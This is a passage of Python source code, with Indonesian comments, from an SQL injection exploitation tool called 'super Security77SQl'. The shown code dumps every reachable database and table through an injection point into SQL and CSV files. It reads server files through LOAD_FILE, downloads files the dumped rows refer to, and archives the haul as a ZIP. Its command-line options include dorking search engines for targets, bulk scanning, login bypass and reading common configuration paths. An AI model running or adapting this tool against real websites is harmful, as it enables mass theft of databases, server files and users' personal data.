                         "mime": mimetypes.guess_type(path)[0] or "application/octet-stream",
                         "source": "embedded-base64-hex"}
                self._asset_cache[val] = entry
                good("File hasil decode Base64/Hex disimpan: %s (%d bytes)" % (path, len(raw)))
                return entry
        urls = []
        local_paths = []
        origin = ""
        if page_url:
            p = urlsplit(page_url)
            origin = "%s://%s" % (p.scheme, p.netloc)
        if val.startswith(("http://", "https://")):
            urls.append(val)
        elif val.startswith("data:"):
            pass
        elif page_url:
            if val.startswith("/"):
                if re.match(r"^/(var|home|srv|www|usr|opt|etc|tmp|data|app|public_html)/", val):
                    local_paths.append(val)
                else:
                    urls.append(origin + val)
            else:
                urls.append(urljoin(page_url, val))
                urls.append(origin + "/" + val.lstrip("/"))
                base = os.path.basename(val.split("?")[0].split("#")[0])
                for d in self._discover_prefixes(page_url, self.page_html)[:18]:
                    dd = d if d.startswith("/") else "/" + d
                    urls.append(origin + dd + base)
                    if "/" in val:
                        urls.append(origin + dd + val.lstrip("/"))
        # dedupe urls
        seen = set()
        urls = [u for u in urls if not (u in seen or seen.add(u))]
        for u in urls[:28]:
            entry = self._download_url_file(u, out_dir, referer=page_url)
            if entry:
                self._asset_cache[val] = entry
                return entry
        # fallback LOAD_FILE via SQLi
        if not self._load_file_fail >= 3 and self.dbms in ("MySQL", "MariaDB", "PostgreSQL"):
            candidates = list(local_paths)
            if val.startswith("/") and not val.startswith("//"):
                candidates.append(val)
            if not val.startswith("/") and not val.startswith(("http://", "https://")):
                rel = val.lstrip("/")
                base = os.path.basename(val.split("?")[0].split("#")[0])
                for root in COMMON_WEB_ROOTS:
                    if "/" in rel:
                        candidates.append(root + "/" + rel)
                    for d in ("uploads", "upload", "images", "image", "img", "files", "file", "media", "assets", "storage"):
                        candidates.append("%s/%s/%s" % (root, d, base))
                    if len(candidates) >= 20:
                        break
            seen_lf = set()
            for lf in [x for x in candidates if not (x in seen_lf or seen_lf.add(x))][:16]:
                data = self.read_file_via_sqli(lf)
                if data:
                    name = os.path.basename(lf)
                    path = self._save_bytes(data, out_dir, name, "file")
                    if path:
                        entry = {"file": os.path.basename(path), "path": path,
                                 "size": len(data),
                                 "mime": mimetypes.guess_type(path)[0] or "application/octet-stream",
                                 "source": "LOAD_FILE", "server_path": lf}
                        self._asset_cache[val] = entry
                        good("File dibaca via LOAD_FILE: %s (%d bytes) <- %s" % (path, len(data), lf))
                        return entry
            self._load_file_fail += 1
        return None

    def extract_files_from_rows(self, db, table, cols_info, rows, tbl_dir, page_url=None):
        """Ekstrak file asli dari baris hasil dump: BLOB, Base64, path/URL, LOAD_FILE."""
        files_dir = os.path.join(tbl_dir, "files")
        os.makedirs(files_dir, exist_ok=True)
        saved = []
        page_url = page_url or self.page_url or current_target()
        bin_idx = [i for i, c in enumerate(cols_info) if self._is_blob_type(c.get("type"))]
        ts_re = re.compile(r"^\d{4}[-/]\d{1,2}[-/]\d{1,2}(?:[ T]\d{1,2}:\d{2}(?::\d{2})?)?$")
        for ri, row in enumerate(rows):
            row_saved_paths = set()
            # 1) kolom BLOB/binary: nilainya sudah berupa hex (0x...)
            for bi in bin_idx:
                if bi >= len(row):
                    continue
                val = str(row[bi] or "").strip()
                if not val or val.upper() == "NULL":
                    continue
                hexv = val[2:] if val.lower().startswith("0x") else val
                if not hexv or len(hexv) % 2:
                    continue
                try:
                    data = binascii.unhexlify(hexv)
                except Exception:
                    continue
                if not data:
                    continue
                # Kalau isi kolom BLOB ternyata path/URL/teks base64, jangan simpan teks mentah
                txt = None
                if len(data) <= 4000 and not looks_binary_bytes(data[:512]):
                    try:
                        cand = data.decode("utf-8")
                        if all(ch in "\r\n\t" or ord(ch) >= 32 for ch in cand):
                            txt = cand.strip()
                    except Exception:
                        txt = None
                if txt:
                    if self._looks_like_file_value(txt):
                        entry = self.download_asset(txt, files_dir, page_url=page_url,
                                                    row_idx=ri, col=cols_info[bi]["name"])
                        if entry:
                            e2 = dict(entry)
                            e2["row"] = ri
                            e2["column"] = cols_info[bi]["name"]
                            saved.append(e2)
                            row_saved_paths.add(e2.get("path"))
                        continue
                    raw2 = self._try_decode_text_blob(txt)
                    if raw2:
                        data = raw2
                    elif not txt or ts_re.match(txt) or re.fullmatch(r"[\d\s.:+\-/_]+", txt):
                        dbg("lewati BLOB teks pendek non-file %s.%s baris %d: %r" %
                            (table, cols_info[bi]["name"], ri, txt[:60]))
                        continue
                hint = None
                for ci, cell in enumerate(row):
                    if ci == bi:
                        continue
                    s = str(cell or "").strip()
                    if s and len(s) < 300 and self._looks_like_file_value(s):
                        hint = s
                        break
                if not hint and txt:
                    hint = os.path.basename(txt.split("?")[0].split("#")[0])
                if not hint:
                    hint = "%s_%s_row%d" % (table, cols_info[bi]["name"], ri)
                path = self._save_bytes(data, files_dir, hint, "%s_%s" % (table, cols_info[bi]["name"]))
                if path:
                    if os.path.abspath(path) in row_saved_paths:
                        continue
                    row_saved_paths.add(os.path.abspath(path))
                    entry = {"row": ri, "column": cols_info[bi]["name"],
                             "file": os.path.basename(path), "path": path,
                             "size": len(data),
                             "mime": mimetypes.guess_type(path)[0] or "application/octet-stream",
                             "source": "database-blob"}
                    saved.append(entry)
                    good("BLOB diekstrak jadi file utuh: %s (%d bytes)" % (path, len(data)))
            # 2) kolom teks: URL/path/nama file/Base64/HEX (prioritas path/URL paling spesifik)
            text_candidates = []
            for ci, c in enumerate(cols_info):
                if ci in bin_idx or ci >= len(row):
                    continue
                val = str(row[ci] or "").strip()
                if not val or val.lower() in ("null", "none"):
                    continue
                if self._looks_like_file_value(val):
                    text_candidates.append((2 if "/" in val or val.startswith(("http://", "https://")) else 1, ci, c, val))
                elif len(val) >= 40:
                    raw = self._try_decode_text_blob(val)
                    if raw:
                        path = self._save_bytes(raw, files_dir,
                                                "%s_%s_row%d" % (table, c["name"], ri),
                                                "%s_%s" % (table, c["name"]))
                        if path:
                            entry = {"row": ri, "column": c["name"],
                                     "file": os.path.basename(path), "path": path,
                                     "size": len(raw),
                                     "mime": mimetypes.guess_type(path)[0] or "application/octet-stream",
                                     "source": "embedded-base64-hex"}
                            saved.append(entry)
                            row_saved_paths.add(os.path.abspath(path))
                            good("File hasil decode Base64/Hex disimpan: %s (%d bytes)" % (path, len(raw)))
            text_candidates.sort(key=lambda t: (-t[0], -len(t[3])))
            for _, ci, c, val in text_candidates:
                entry = self.download_asset(val, files_dir, page_url=page_url, row_idx=ri, col=c["name"])
                if entry:
                    ep = os.path.abspath(entry.get("path", ""))
                    if ep in row_saved_paths:
                        continue
                    row_saved_paths.add(ep)
                    e2 = dict(entry)
                    e2["row"] = ri
                    e2["column"] = c["name"]
                    saved.append(e2)
        return saved

    # ---- tulis hasil dump tabel -------------------------------------------
    def _sql_ident(self, name):
        n = str(name)
        if self.dbms == "Microsoft SQL Server":
            return "[%s]" % n.replace("]", "]]")
        if self.dbms in ("MySQL", "MariaDB"):
            if self._mysql_simple_ident(n):
                return n
            return "`%s`" % n.replace("`", "``")
        return '"%s"' % n.replace('"', '""')

    def _escape_sql_text(self, val):
        s = "" if val is None else str(val)
        return "'" + s.replace("\\", "\\\\").replace("'", "''") + "'"

    def _sql_type(self, ctype):
        tp = (ctype or "TEXT").strip().upper()
        if self.dbms in ("MySQL", "MariaDB"):
            if "(" in tp:
                return tp
            base_tp = tp.split("(")[0]
            if base_tp in ("VARCHAR", "CHAR", "ENUM", "SET"):
                return "TEXT"
            if base_tp in ("VARBINARY", "BINARY"):
                return "BLOB"
            if base_tp in ("INT", "INTEGER", "BIGINT", "SMALLINT", "TINYINT", "MEDIUMINT",
                           "TEXT", "TINYTEXT", "MEDIUMTEXT", "LONGTEXT", "BLOB", "TINYBLOB",
                           "MEDIUMBLOB", "LONGBLOB", "DATE", "DATETIME", "TIMESTAMP", "TIME",
                           "YEAR", "DECIMAL", "NUMERIC", "FLOAT", "DOUBLE", "BIT", "JSON"):
                return base_tp
            if base_tp in ("BOOLEAN", "BOOL"):
                return "TINYINT(1)"
            return "TEXT"
        if self.dbms == "PostgreSQL":
            mp = {"VARCHAR": "TEXT", "CHAR": "TEXT", "INT": "INTEGER", "DATETIME": "TIMESTAMP",
                  "LONGTEXT": "TEXT", "LONGBLOB": "BYTEA", "BLOB": "BYTEA", "TINYINT": "SMALLINT",
                  "MEDIUMINT": "INTEGER", "BIGINT": "BIGINT"}
            return mp.get(tp.split("(")[0], tp)
        if self.dbms == "Microsoft SQL Server":
            mp = {"VARCHAR": "NVARCHAR(MAX)", "TEXT": "NVARCHAR(MAX)", "LONGTEXT": "NVARCHAR(MAX)",
                  "LONGBLOB": "VARBINARY(MAX)", "BLOB": "VARBINARY(MAX)", "DATETIME": "DATETIME2"}
            return mp.get(tp.split("(")[0], tp)
        if self.dbms == "SQLite":
            return tp if tp else "TEXT"
        return tp

    def _schema_lines(self, db, table, cols_info):
        lines = ["-- Database: %s" % db, "-- Tabel: %s" % table,
                 "CREATE TABLE IF NOT EXISTS %s.%s (" % (self._sql_ident(db), self._sql_ident(table))]
        defs = []
        for c in cols_info:
            defs.append("  %s %s" % (self._sql_ident(c["name"]), self._sql_type(c.get("type"))))
        lines.append(",\n".join(defs))
        lines.append(");")
        return lines

    def _write_table_dump(self, tbl_dir, db, table, cols_info, rows):
        os.makedirs(tbl_dir, exist_ok=True)
        cols = [c["name"] for c in cols_info]
        with open(os.path.join(tbl_dir, "columns.txt"), "w", encoding="utf-8") as fh:
            fh.write("\n".join(cols) + "\n")
        # Bersihkan output JSON data lama bila ada; data dump sekarang SQL + CSV.
        for stale in ("data.json", "columns.json"):
            sp = os.path.join(tbl_dir, stale)
            if os.path.exists(sp):
                try:
                    os.remove(sp)
                except Exception:
                    pass
        schema = self._schema_lines(db, table, cols_info)
        schema_txt = "\n".join(schema) + "\n"
        with open(os.path.join(tbl_dir, "schema.sql"), "w", encoding="utf-8") as fh:
            fh.write(schema_txt)
        csv_path = os.path.join(tbl_dir, "data.csv")
        with open(csv_path, "w", newline="", encoding="utf-8", errors="replace") as fh:
            w = csv.writer(fh)
            w.writerow(cols)
            for row in rows:
                w.writerow(["" if v is None else v for v in row])
        sql_path = os.path.join(tbl_dir, "dump.sql")
        with open(sql_path, "w", encoding="utf-8", errors="replace") as fh:
            fh.write("-- Data tabel %s.%s (%d baris)\n" % (db, table, len(rows)))
            fh.write(schema_txt)
            fh.write("\n")
            for row in rows:
                vals = []
                for ci, val in enumerate(row):
                    sval = "" if val is None else str(val)
                    is_bin = self._is_blob_type(cols_info[ci].get("type")) if ci < len(cols_info) else False
                    if is_bin and re.fullmatch(r"0x[0-9a-fA-F]+", sval):
                        vals.append(sval)
                    else:
                        vals.append(self._escape_sql_text(sval))
                fh.write("INSERT INTO %s.%s (%s) VALUES (%s);\n" %
                         (self._sql_ident(db), self._sql_ident(table),
                          ",".join(self._sql_ident(c) for c in cols), ",".join(vals)))
        good("Data dump disimpan: %s (dump.sql, data.csv, schema.sql; %d baris)" %
             (tbl_dir, len(rows)))
        return schema_txt, sql_path, csv_path

    def dump_table_outputs(self, url, output_dir, table, columns="*", db=None,
                           where=None, start=0, stop=None):
        """Dump satu tabel ke file SQL + CSV (+ file asli) tanpa output JSON data."""
        db = db or self.current_db()
        site_name = website_folder_name(url)
        site_folder = os.path.join(output_dir, site_name)
        cols_info = self.columns_info(table, db)
        if not cols_info:
            warn("Kolom tabel %s.%s tidak terbaca" % (db, table))
            return {"dir": None, "rows": 0, "files": 0}
        if columns and columns != "*" and columns != ["*"]:
            if isinstance(columns, str):
                wanted = [x.strip() for x in columns.split(",") if x.strip()]
            else:
                wanted = list(columns)
            by_name = {c["name"]: c for c in cols_info}
            cols_info = [by_name.get(n, {"name": n, "type": ""}) for n in wanted]
        cols = [c["name"] for c in cols_info]
        tbl_dir = os.path.join(site_folder, "dump-%s.%s" % (self._safe_dir(db), self._safe_dir(table)))
        os.makedirs(tbl_dir, exist_ok=True)
        rows = self.dump_table_rows(table, cols, db=db, where=where, start=start, stop=stop, progress=True)
        self._write_table_dump(tbl_dir, db, table, cols_info, rows)
        files_here = []
        if not CONF.get("no_files") and rows:
            try:
                files_here = self.extract_files_from_rows(db, table, cols_info, rows, tbl_dir,
                                                          page_url=url)
            except Exception as e:
                err("Gagal ekstrak file %s.%s: %s" % (db, table, e))
        if files_here:
            good("File asli dari %s.%s: %d tersimpan di %s/files/" %
                 (db, table, len(files_here), tbl_dir))
        return {"dir": tbl_dir, "rows": len(rows), "files": len(files_here),
                "sql": os.path.join(tbl_dir, "dump.sql"),
                "csv": os.path.join(tbl_dir, "data.csv")}

    # ---- dump semua database ----------------------------------------------
    def dump_all(self, url, output_dir):
        site_name = website_folder_name(url)
        site_folder = os.path.join(output_dir, site_name)
        dump_root = os.path.join(site_folder, "dump-all-" + site_name)
        os.makedirs(dump_root, exist_ok=True)
        self.page_url = self.page_url or url
        if not self.page_html:
            try:
                r = self.req.send(self.point, self.point.value)
                if r.ok:
                    self.page_html = r.text
            except Exception:
                pass
        self._discover_prefixes(self.page_url, self.page_html)
        info("Mulai dump-all (database -> tabel -> kolom -> data -> file asli)")

        force_db = CONF.get("db")
        if force_db:
            db_list = [force_db]
        else:
            db_list = self.dbs()
        skipped = []
        if not CONF.get("include_system_dbs", True):
            for db in list(db_list):
                if str(db).lower() in SYSTEM_DBS:
                    skipped.append(db)
                    db_list.remove(db)
        elif not force_db and self.dbms in ("MySQL", "MariaDB"):
            # Pastikan information_schema ikut di-dump bila bisa dibaca
            if not any(str(x).lower() == "information_schema" for x in db_list):
                try:
                    if self.tables("information_schema"):
                        db_list.insert(0, "information_schema")
                        info("information_schema ditambahkan ke daftar dump")
                except Exception:
                    pass
        if not db_list:
            cur = self.current_db()
            if cur:
                db_list = [cur]
        if not db_list:
            err("Tidak bisa menemukan daftar database")
            return {"output_dir": dump_root, "databases": [], "files": 0}
        info("Database akan di-dump (%d): %s" % (len(db_list), ", ".join(db_list[:30])))
        if skipped:
            info("Database sistem dilewati (hapus --exclude-system-dbs untuk ikut dump): %s" % ", ".join(skipped))

        manifest = {"url": url, "site": site_name,
                    "generated": time.strftime("%Y-%m-%d %H:%M:%S"),
                    "data_formats": ["sql", "csv"],
                    "databases": [], "files": [], "skipped_system_dbs": skipped}
        total_tables = 0
        total_rows = 0
        total_files = 0
        total_dbs = len(db_list)
        all_sql_parts = []
        for di, db in enumerate(db_list, 1):
            progress_msg("[DB %d/%d] %s: mengambil daftar tabel..." % (di, total_dbs, db))
            try:
                tables = self.tables(db)
            except Exception as e:
                err("Gagal ambil tabel database %s: %s" % (db, e))
                continue
            if not tables:
                warn("Database %s tidak punya tabel terdeteksi" % db)
                continue
            info("[DB %d/%d] %s: %d tabel -> %s" % (di, total_dbs, db, len(tables), ", ".join(tables[:25])))
            db_dir = os.path.join(dump_root, self._safe_dir(db))
            os.makedirs(db_dir, exist_ok=True)
            db_man = {"name": db, "tables": []}
            db_sql_parts = ["-- Dump database %s\n" % db]
            for ti, tbl in enumerate(tables, 1):
                total_tables += 1
                progress_msg("[TABEL %d/%d] %s.%s: mengambil kolom..." % (ti, len(tables), db, tbl))
                try:
                    cols_info = self.columns_info(tbl, db)
                except Exception as e:
                    err("Gagal ambil kolom %s.%s: %s" % (db, tbl, e))
                    continue
                if not cols_info:
                    warn("Tabel %s.%s dilewati (kolom tidak terbaca)" % (db, tbl))
                    continue
                cols = [c["name"] for c in cols_info]
                info("  Kolom %s.%s (%d): %s" % (db, tbl, len(cols), ", ".join(cols)))
                tbl_dir = os.path.join(db_dir, self._safe_dir(tbl))
                os.makedirs(tbl_dir, exist_ok=True)
                try:
                    rows = self.dump_table_rows(tbl, cols, db=db, progress=True)
                except KeyboardInterrupt:
                    raise
                except Exception as e:
                    err("Gagal dump %s.%s: %s" % (db, tbl, e))
                    rows = []
                total_rows += len(rows)
                schema_txt, _, _ = self._write_table_dump(tbl_dir, db, tbl, cols_info, rows)
                try:
                    with open(os.path.join(tbl_dir, "dump.sql"), "r", encoding="utf-8", errors="replace") as sf:
                        db_sql_parts.append(sf.read())
                except Exception:
                    pass
                files_here = []
                if not CONF.get("no_files") and rows:
                    try:
                        files_here = self.extract_files_from_rows(db, tbl, cols_info, rows, tbl_dir,
                                                                  page_url=url)
                    except Exception as e:
                        err("Gagal ekstrak file %s.%s: %s" % (db, tbl, e))
                total_files += len(files_here)
                for fe in files_here:
                    fe["db"] = db
                    fe["table"] = tbl
                    manifest["files"].append(fe)
                if files_here:
                    good("Tabel %s.%s: %d file asli tersimpan di %s/files/" %
                         (db, tbl, len(files_here), os.path.relpath(tbl_dir, dump_root)))
                db_man["tables"].append({
                    "name": tbl, "columns": cols_info, "rows": len(rows),
                    "dir": os.path.relpath(tbl_dir, dump_root),
                    "sql": os.path.relpath(os.path.join(tbl_dir, "dump.sql"), dump_root),
                    "csv": os.path.relpath(os.path.join(tbl_dir, "data.csv"), dump_root),
                    "files": len(files_here),
                })
            if db_sql_parts:
                try:
                    with open(os.path.join(db_dir, "dump.sql"), "w", encoding="utf-8", errors="replace") as fh:
                        fh.write("\n".join(db_sql_parts) + "\n")
                    all_sql_parts.append("-- ==================== DATABASE: %s ====================\n" % db)
                    all_sql_parts.extend(db_sql_parts)
                    all_sql_parts.append("\n")
                except Exception as e:
                    dbg("gagal tulis dump.sql database %s: %s" % (db, e))
            manifest["databases"].append(db_man)

        if all_sql_parts:
            try:
                with open(os.path.join(dump_root, "dump.sql"), "w", encoding="utf-8", errors="replace") as fh:
                    fh.write("\n".join(all_sql_parts) + "\n")
                good("SQL gabungan semua database: %s" % os.path.join(dump_root, "dump.sql"))
            except Exception as e:
                dbg("gagal tulis dump.sql gabungan: %s" % e)
        manifest_path = os.path.join(dump_root, "manifest.json")
        with open(manifest_path, "w", encoding="utf-8") as fh:
            json.dump(manifest, fh, indent=2, ensure_ascii=False)
        # unduh juga file yang dirujuk halaman (gambar/js/pdf di HTML)
        if not CONF.get("no_files") and self.page_html:
            try:
                page_dir = os.path.join(dump_root, "page_files")
                scan_files_from_text(self.page_html, url, page_dir,
                                     session=self.http_sess, quiet=False)
            except Exception as e:
                dbg("gagal unduh file halaman: %s" % e)
        zip_path = os.path.join(output_dir, "dump-all-%s.zip" % site_name)
        try:
            zip_folder(dump_root, zip_path)
            good("ARSIP UNDUH (database + file asli): %s" % zip_path)
        except Exception as e:
            err("Gagal membuat ZIP dump-all: %s" % e)
        good("DUMP-ALL SELESAI: %d database, %d tabel, %d baris, %d file asli. Folder: %s" %
             (len(manifest["databases"]), total_tables, total_rows, total_files, dump_root))
        return {"output_dir": dump_root, "manifest": manifest_path, "zip": zip_path,
                "databases": len(manifest["databases"]), "tables": total_tables,
                "rows": total_rows, "files": total_files,
                "format": "sql+csv"}


# ---------------------------------------------------------------------------
# File downloader dari hasil dump / URL rentan
# ---------------------------------------------------------------------------
def is_file_url(url):
    return bool(FILE_EXT_RE.search(url or ""))


def guess_filename(url, data):
    p = urlparse(url)
    name = os.path.basename(unquote(p.path))
    name = re.sub(r'[\x00-\x1f<>:"|?*]+', "_", name).strip(" .")
    ext_guess = guess_ext_from_bytes(data[:64]) if data else ".bin"
    if not name:
        name = "file_%s%s" % (rnd_str(6), ext_guess if ext_guess != ".bin" else ".bin")
    elif "." not in name:
        name = name + (ext_guess if ext_guess != ".bin" else ".bin")
    elif ext_guess != ".bin":
        base, ext = os.path.splitext(name)
        ext_l = ext.lower()
        aliases = {".jpg": (".jpg", ".jpeg"), ".jpeg": (".jpg", ".jpeg"),
                   ".tif": (".tif", ".tiff"), ".tiff": (".tif", ".tiff")}
        allowed = aliases.get(ext_guess, (ext_guess,))
        office = (".docx", ".xlsx", ".pptx", ".odt", ".ods", ".odp", ".epub")
        if ext_l not in allowed and not (ext_guess == ".zip" and ext_l in office):
            if ext_l in (".jpg", ".jpeg", ".png", ".gif", ".bmp", ".webp", ".svg", ".ico",
                         ".pdf", ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".zip",
                         ".rar", ".7z", ".gz", ".tar", ".mp4", ".mp3", ".avi", ".mov",
                         ".wmv", ".txt", ".csv", ".xml", ".json", ".bin"):
                name = base + ext_guess
    return name


def download_file(url, out_dir, session=None, quiet=False):
    sess = session or requests.Session()
    os.makedirs(out_dir, exist_ok=True)
    try:
        r = sess.get(url, headers={"User-Agent": UA, "Accept": "*/*"},
                     timeout=CONF.get("timeout", 30) or 30, verify=False, stream=True,
                     allow_redirects=True)
        if r.status_code != 200 or not r.content:
            return None
        data = r.content
        ctype = (r.headers.get("Content-Type") or "").lower()
        url_ext = guess_ext_from_name(urlsplit(url).path)
        head = data[:300].lstrip().lower()
        binary_ext = (".jpg", ".jpeg", ".png", ".gif", ".bmp", ".webp", ".ico", ".pdf",
                      ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".zip", ".rar",
                      ".7z", ".gz", ".tar", ".mp4", ".mp3", ".avi", ".mov", ".wmv")
        if head.startswith((b"<!doctype html", b"<html")) and url_ext not in (".html", ".htm", ".txt", ".xml", ".svg"):
            return None
        if "text/html" in ctype and url_ext not in (".html", ".htm", ".txt", ".xml", ".svg"):
            return None
        if url_ext in binary_ext and "json" in ctype:
            return None
        name = guess_filename(url, data)
        path = os.path.join(out_dir, name)
        base, ext = os.path.splitext(name)
        i = 1
        while os.path.exists(path):
            path = os.path.join(out_dir, "%s_%d%s" % (base, i, ext))
            i += 1
        with open(path, "wb") as f:
            f.write(data)
        if not quiet:
            good("File diunduh: %s (%d bytes) <- %s" % (path, len(data), url))
        return path
    except Exception as e:
        dbg("download gagal %s: %s" % (url, e))
        return None


def scan_files_from_text(text, base_url, out_dir, session=None, quiet=False):
    """Cari referensi file (gambar, pdf, dll) dalam teks/HTML dan unduh."""
    if not os.path.isdir(out_dir):
        os.makedirs(out_dir, exist_ok=True)
    text = text or ""
    found = []

    def add(u):
        u = html_lib.unescape((u or "").strip().strip('"\' '))
        if not u or u.startswith(("data:", "javascript:", "mailto:", "#")):
            return
        if u.startswith("//"):
            p = urlsplit(base_url)
            u = "%s:%s" % (p.scheme, u)
            abs_u = u
        else:
            abs_u = urljoin(base_url, u)
        if is_file_url(abs_u) and abs_u not in found:
            found.append(abs_u)

    for m in re.finditer(r'https?://[^\s"\'<>()]+', text):
        add(m.group(0))
    for m in re.finditer(r'(?:src|href|data-src|data-original|poster)\s*=\s*["\']([^"\']+)["\']', text, re.I):
        add(m.group(1))
    for m in re.finditer(r'srcset\s*=\s*["\']([^"\']+)["\']', text, re.I):
        for part in m.group(1).split(","):
            add(part.strip().split(" ")[0])
    for m in re.finditer(r'url\(\s*["\']?([^"\')]+)["\']?\s*\)', text, re.I):
        add(m.group(1))
    downloaded = []
    for u in found[:200]:
        path = download_file(u, out_dir, session=session, quiet=quiet)
        if path:
            downloaded.append(path)
    return downloaded


# ---------------------------------------------------------------------------
# CLI utama
# ---------------------------------------------------------------------------
def build_parser():
    ap = argparse.ArgumentParser(
        prog="super Security77SQl",
        description="SQL injection scanner: blank-page detection + fast detection + enumeration/dump + file download.",
    )
    ap.add_argument("--version", action="version", version="%s %s" % (APP, VERSION))

    tg = ap.add_argument_group("Target")
    tg.add_argument("-u", "--url", help="Target URL (e.g. http://site.com/vuln.php?id=1)")
    tg.add_argument("-m", "--bulkfile", help="Scan multiple targets from a text file (one URL per line)")
    tg.add_argument("-r", "--requestfile", help="Load HTTP request from a file (not implemented fully)")
    tg.add_argument("-g", "--dork", help="Process search engine dork results as target URLs")
    tg.add_argument("--site", help="Restrict dork to domain (adds site:)")
    tg.add_argument("-l", "--login", help="Target login page untuk SQL login bypass (POST)")

    sea = ap.add_argument_group("Dork / Search engine")
    sea.add_argument("-s", "--start", type=int, default=1, help="Start page (default 1)")
    sea.add_argument("-e", "--end", type=int, default=10, help="End page (default 10, max ~10)")
    sea.add_argument("--engine", choices=["auto", "bing", "ddg", "serper", "google"], default="auto",
                     help="Search engine (default auto: serper/google if keys set, else bing)")
    sea.add_argument("--delay", type=float, default=1.5, help="Delay between pages (default 1.5)")
    sea.add_argument("-o", "--out", default="results.json", help="Output file for dork URLs")

    req = ap.add_argument_group("Request")
    req.add_argument("-A", "--user-agent", dest="user_agent", help="HTTP User-Agent header value")
    req.add_argument("-H", "--header", action="append", dest="headers", help="Extra header (e.g. \"X-Forwarded-For: 127.0.0.1\")")
    req.add_argument("-X", "--method", dest="method", default="GET", help="Force HTTP method (default GET)")
    req.add_argument("--data", dest="data", help="POST data string (e.g. \"id=1\")")
    req.add_argument("--cookie", dest="cookies", help="HTTP Cookie header value")
    req.add_argument("--proxy", dest="proxy", help="Use a proxy to connect")
    req.add_argument("--delay-req", type=float, dest="delay_req", default=0.0, help="Delay between HTTP requests (default 0)")
    req.add_argument("--timeout", type=int, default=20, help="Seconds to wait before timeout (default 20)")
    req.add_argument("--retries", type=int, default=2, help="Retries on timeout (default 2)")
    req.add_argument("--random-agent", action="store_true", default=False, help="Random User-Agent per request")
    req.add_argument("--referer", dest="referer", help="HTTP Referer header value")
    req.add_argument("--no-redirect", action="store_true", default=False, help="Do not follow HTTP redirects")
    req.add_argument("--test-cookie", action="store_true", default=False, help="Test cookie values as injection points")
    req.add_argument("--test-ua", action="store_true", default=False, help="Test User-Agent header as injection point")

    inj = ap.add_argument_group("Injection")
    inj.add_argument("-p", "--parameter", dest="parameter", help="Testable parameter(s)")
    inj.add_argument("--level", type=int, default=1, help="Level of tests (1-3, default 1)")
    inj.add_argument("--technique", dest="technique", default="BEUSTQ", help="SQLi techniques (default BEUSTQ)")
    inj.add_argument("--dbms", dest="dbms", help="Force back-end DBMS")
    inj.add_argument("--prefix", dest="prefix", help="Injection payload prefix")
    inj.add_argument("--suffix", dest="suffix", help="Injection payload suffix")
    inj.add_argument("--tamper", dest="tamper", help="Tamper script name")
    inj.add_argument("--sleep", type=int, default=5, help="Seconds for time-based delay (default 5)")
    inj.add_argument("--threads", type=int, default=10, help="Jumlah thread scan paralel (default 10)")
    inj.add_argument("--risk", type=int, default=1, choices=[1, 2, 3], help="Risk level (1-3, default 1)")
    inj.add_argument("--blitz", action="store_true", default=False, help="Mode cepat (hanya heuristik + error/union singkat)")
    inj.add_argument("--thorough", action="store_true", default=False, help="Uji semua boundary/payload lebih menyeluruh")

    enum = ap.add_argument_group("Enumeration / Dump")
    enum.add_argument("-f", "--fingerprint", action="store_true", help="Extensive DBMS version fingerprint")
    enum.add_argument("-b", "--banner", action="store_true", help="Retrieve DBMS banner")
    enum.add_argument("--current-user", action="store_true", help="Retrieve DBMS current user")
    enum.add_argument("--current-db", action="store_true", help="Retrieve DBMS current database")
    enum.add_argument("--hostname", action="store_true", help="Retrieve DBMS server hostname")
    enum.add_argument("--dbs", action="store_true", help="Enumerate DBMS databases")
    enum.add_argument("--tables", action="store_true", help="Enumerate DBMS database tables")
    enum.add_argument("--columns", action="store_true", help="Enumerate DBMS database table columns")
    enum.add_argument("--count", action="store_true", help="Retrieve number of entries")
    enum.add_argument("--dump", action="store_true", help="Dump DBMS database table entries")
    enum.add_argument("--dump-all", action="store_true", help="Dump entries of all DBMS database tables (termasuk information_schema)")
    enum.add_argument("--include-system-dbs", dest="include_system_dbs", action="store_true", default=True,
                      help="Ikut dump database sistem seperti information_schema/mysql (default: aktif)")
    enum.add_argument("--exclude-system-dbs", dest="include_system_dbs", action="store_false",
                      help="Lewati database sistem saat --dump-all")
    enum.add_argument("--max-rows", dest="max_rows", type=int, default=0, help="Batas maksimum baris per tabel saat dump (0 = semua)")
    enum.add_argument("--blob-chunk", dest="blob_chunk", type=int, default=2048, help="Ukuran chunk baca BLOB/file via SQLi (default 2048)")
    enum.add_argument("--max-cell-len", dest="max_cell_len", type=int, default=2 * 1024 * 1024, help="Batas panjang sel/baris (default 2MB)")
    enum.add_argument("-D", dest="db", help="DBMS database to enumerate")
    enum.add_argument("-T", dest="tbl", help="DBMS database table(s) to enumerate")
    enum.add_argument("-C", dest="col", help="DBMS database table column(s) to enumerate")
    enum.add_argument("--where", dest="where", help="WHERE condition while table dumping")
    enum.add_argument("--dump-start", dest="dump_start", type=int, default=0, help="First dump entry (default 0)")
    enum.add_argument("--stop", dest="dump_stop", type=int, default=None, help="Last dump entry")
    enum.add_argument("--file-read", dest="file_read", help="Read file dari server via SQLi LOAD_FILE()/HEX/BASE64 (path lengkap, contoh: /var/www/html/uploads/foto.jpg)")
    enum.add_argument("--file-read-common", action="store_true", help="Coba baca path file umum (uploads, gambar, dokumen, konfigurasi) secara otomatis")
    enum.add_argument("--file-read-threads", type=int, default=10, help="Jumlah thread untuk baca banyak file secara bersamaan (default 10)")

    outg = ap.add_argument_group("Output / Download")
    outg.add_argument("--output-dir", dest="output_dir", default="output", help="Custom output directory path")
    outg.add_argument("--download-files", action="store_true", help="Download files (images, PDFs, etc.) found")
    outg.add_argument("--download-all-files", dest="download_all_files", action="store_true", default=False,
                      help="Unduh semua file yang dirujuk halaman/data dump")
    outg.add_argument("--no-files", dest="no_files", action="store_true", default=False,
                      help="Jangan ekstrak/unduh file dari data dump")
    outg.add_argument("--report-json", dest="report_json", help="Store run results to JSON file")
    outg.add_argument("-v", "--verbose", action="store_true", default=False, help="Verbose output")
    outg.add_argument("--quiet", action="store_true", default=False, help="Sembunyikan log payload/progres injeksi")
    outg.add_argument("--batch", action="store_true", default=False, help="Never ask for user input")
    return ap


def show_enum_results(entry, db=None, tbl=None):
    d = entry.get("data") or {}
    meta = []
    for key, label in [
        ("banner", "Banner DBMS"),
        ("current_user", "User saat ini"),
        ("current_db", "Database saat ini"),
        ("hostname", "Hostname"),
    ]:
        if key in d and d[key] is not None and not isinstance(d[key], (list, tuple, dict)):
            meta.append([label, str(d[key])])
    if meta:
        print_table("INFORMASI DBMS", ["Item", "Nilai"], meta, align=["l", "l"])

